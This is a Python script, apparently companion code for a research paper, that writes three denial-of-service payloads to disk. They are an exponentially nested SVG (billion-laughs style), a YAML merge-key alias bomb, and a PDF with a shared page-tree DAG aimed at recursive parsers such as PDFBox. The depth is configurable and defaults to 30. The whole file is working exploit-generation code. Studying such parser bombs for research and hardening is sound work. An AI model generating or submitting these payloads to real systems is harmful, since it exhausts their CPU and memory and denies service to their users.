#!/usr/bin/env python3
"""
Generate the structured-data DoS payloads described in the prior work cited in the accompanying paper.

These payloads instantiate the many-to-many Topology and, when parsed by a vulnerable
library, activate the recursive Traversal -- causing time/space blow-up exponential in the
nesting depth. Depth is deliberately parameterised: keep it modest for demonstrations.

Usage:  python3 gen_payloads.py [OUTDIR] [DEPTH]
"""
import sys, os

OUT = sys.argv[1] if len(sys.argv) > 1 else os.path.join(os.path.dirname(__file__), "..",
                                                          "src", "main", "resources", "payloads")
DEPTH = int(sys.argv[2]) if len(sys.argv) > 2 else 30


def write(path, data, mode="w"):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, mode) as f:
        f.write(data)
    print(f"wrote {path} ({os.path.getsize(path)} bytes)")


# ----------------------------------------------------------------------------- SVG
def svg_billion_laughs(depth):
    """Nested <g>/<use> (paper Listing 1.2). Each group re-uses the two groups one level
    deeper, so rendering visits 2^depth nodes from a tiny document."""
    lines = ['<?xml version="1.0" encoding="UTF-8"?>',
             '<svg xmlns="http://www.w3.org/2000/svg" '
             'xmlns:xlink="http://www.w3.org/1999/xlink" width="100" height="100">',
             f'  <!-- billion-laughs style SVG, nesting depth {depth}: expands to 2^{depth} nodes -->']
    # deepest level: a concrete drawable
    lines.append(f'  <rect id="t{depth}a" width="1" height="1"/>')
    lines.append(f'  <rect id="t{depth}b" width="1" height="1"/>')
    for i in range(depth - 1, -1, -1):
        for tag in ("a", "b"):
            lines.append(f'  <g id="t{i}{tag}">')
            lines.append(f'    <use xlink:href="#t{i+1}a"/>')
            lines.append(f'    <use xlink:href="#t{i+1}b"/>')
            lines.append(f'  </g>')
    lines.append('  <use xlink:href="#t0a"/>')
    lines.append('  <use xlink:href="#t0b"/>')
    lines.append('</svg>')
    return "\n".join(lines) + "\n"


# ---------------------------------------------------------------------------- YAML
def yaml_merge_bomb(depth):
    """Nested merge keys + aliases (paper Listing 1.4). Anchors a0.. each merge two deeper
    anchors, so resolving the '<<' merge does 2^depth work."""
    lines = ["# YAML merge-key/alias bomb (paper Listing 1.4).",
             f"# Nesting depth {depth}: resolving the merges expands to 2^{depth} maps.",
             "a%d: &a%d {k: v}" % (depth, depth)]
    for i in range(depth - 1, -1, -1):
        # each level merges the two maps one level deeper via the '<<' merge key
        lines.append("a%d: &a%d" % (i, i))
        lines.append("  <<: [*a%d, *a%d]" % (i + 1, i + 1))
        lines.append("  k%d: v" % i)
    lines.append("boom:")
    lines.append("  <<: [*a0, *a0]")
    return "\n".join(lines) + "\n"


# ----------------------------------------------------------------------------- PDF
def pdf_page_tree_bomb(depth):
    """A PDF whose Pages tree is a many-to-many DAG: each intermediate Pages node lists the
    SAME two deeper nodes as Kids, so a parser that recursively walks the Page Tree (e.g.
    PDFBox checkPagesDictionary) does 2^depth work. Built with a correct xref table."""
    objs = {}   # id -> body bytes (without "N 0 obj"/"endobj")
    # object 1: catalog ; object 2: root Pages
    objs[1] = b"<< /Type /Catalog /Pages 2 0 R >>"
    # leaf page (a real page so the file is valid)
    leaf_id = 3
    objs[leaf_id] = (b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 10 10] >>")
    # build 'depth' levels of intermediate Pages nodes, each pointing at the two below.
    # level d nodes are ids (4 + 2*k) and (5 + 2*k). deepest level's kids = the leaf.
    next_id = 4
    level_ids = [leaf_id, leaf_id]  # both children of the deepest interior node are the leaf
    top = leaf_id
    for _ in range(depth):
        a, b = next_id, next_id + 1
        next_id += 2
        kids = b"[ %d 0 R %d 0 R ]" % (level_ids[0], level_ids[1])
        node = b"<< /Type /Pages /Kids %s /Count 2 >>" % kids
        objs[a] = node
        objs[b] = node  # identical structure -> shared subtree (many-to-many)
        level_ids = [a, b]
        top = a
    # root Pages node points at the two top interior nodes
    objs[2] = b"<< /Type /Pages /Kids [ %d 0 R %d 0 R ] /Count 2 >>" % (level_ids[0], level_ids[1])

    # serialise with xref
    max_id = max(objs)
    out = bytearray(b"%PDF-1.5\n%\xe2\xe3\xcf\xd3\n")
    offsets = {}
    for oid in range(1, max_id + 1):
        body = objs.get(oid)
        if body is None:
            continue
        offsets[oid] = len(out)
        out += b"%d 0 obj\n" % oid
        out += body + b"\n"
        out += b"endobj\n"
    xref_pos = len(out)
    out += b"xref\n"
    out += b"0 %d\n" % (max_id + 1)
    out += b"0000000000 65535 f \n"
    for oid in range(1, max_id + 1):
        if oid in offsets:
            out += b"%010d 00000 n \n" % offsets[oid]
        else:
            out += b"0000000000 65535 f \n"
    out += b"trailer\n<< /Size %d /Root 1 0 R >>\n" % (max_id + 1)
    out += b"startxref\n%d\n%%%%EOF\n" % xref_pos
    return bytes(out)


if __name__ == "__main__":
    outdir = os.path.abspath(OUT)
    write(os.path.join(outdir, "billion-laughs.svg"), svg_billion_laughs(DEPTH))
    write(os.path.join(outdir, "merge-bomb.yaml"), yaml_merge_bomb(DEPTH))
    write(os.path.join(outdir, "page-tree-bomb.pdf"), pdf_page_tree_bomb(DEPTH), mode="wb")
    print("\nDepth = %d. Scale with:  python3 gen_payloads.py <outdir> <depth>" % DEPTH)
